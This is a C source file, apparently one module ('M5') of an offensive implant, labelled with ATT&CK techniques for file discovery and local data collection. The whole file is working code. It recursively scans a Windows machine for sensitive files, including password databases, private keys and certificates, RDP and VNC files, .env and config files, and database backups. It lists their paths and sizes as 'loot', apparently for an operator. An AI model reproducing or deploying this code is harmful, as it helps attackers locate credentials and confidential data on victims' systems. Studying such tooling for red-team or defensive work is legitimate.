/*
 * loot.c — File Discovery (M5)
 *
 * ATT&CK: T1083 (File and Directory Discovery)
 *         T1005 (Data from Local System)
 */

#include "loot.h"
#include <windows.h>
#include <stdio.h>
#include <string.h>

static const char *interesting_exts[] = {
    ".doc", ".docx", ".xls", ".xlsx", ".pdf",
    ".ppt", ".pptx", ".txt", ".csv",
    ".kdbx", ".key", ".pem", ".pfx", ".p12",
    ".rdp", ".vnc",
    ".conf", ".config", ".ini", ".env",
    ".sql", ".bak",
    NULL
};

static int is_interesting(const char *filename)
{
    const char *dot = strrchr(filename, '.');
    if (!dot) return 0;

    for (int i = 0; interesting_exts[i]; i++) {
        if (_stricmp(dot, interesting_exts[i]) == 0)
            return 1;
    }
    return 0;
}

static int scan_recursive(const char *path, char *output, size_t output_size,
                          size_t *offset, int depth, int max_depth, int *count)
{
    if (max_depth > 0 && depth > max_depth) return 0;

    char search_path[MAX_PATH + 4];
    snprintf(search_path, sizeof(search_path), "%s\\*", path);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search_path, &fd);
    if (hFind == INVALID_HANDLE_VALUE) return 0;

    do {
        if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0)
            continue;

        char full_path[MAX_PATH * 2];
        snprintf(full_path, sizeof(full_path), "%s\\%s", path, fd.cFileName);

        if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_SYSTEM))
                scan_recursive(full_path, output, output_size,
                               offset, depth + 1, max_depth, count);
        } else {
            if (is_interesting(fd.cFileName)) {
                ULARGE_INTEGER filesize;
                filesize.LowPart = fd.nFileSizeLow;
                filesize.HighPart = fd.nFileSizeHigh;

                int written = snprintf(output + *offset, output_size - *offset,
                                       "%s (%llu bytes)\n",
                                       full_path, filesize.QuadPart);
                if (written > 0 && (size_t)written < output_size - *offset) {
                    *offset += (size_t)written;
                    (*count)++;
                }
            }
        }
    } while (FindNextFileA(hFind, &fd) && *offset < output_size - 256);

    FindClose(hFind);
    return 0;
}

int loot_scan(const char *path, char *output, size_t output_size, int max_depth)
{
    if (!path || !output || output_size == 0) return -1;

    output[0] = '\0';
    size_t offset = 0;
    int count = 0;

    scan_recursive(path, output, output_size, &offset, 0, max_depth, &count);

    if (count == 0) {
        snprintf(output, output_size, "loot: no interesting files found in %s\n", path);
    } else {
        int n = snprintf(output + offset, output_size - offset,
                         "\n--- %d files found ---\n", count);
        if (n > 0) offset += (size_t)n;
    }

    printf("[loot] scanned %s: %d files found\n", path, count);
    return count;
}
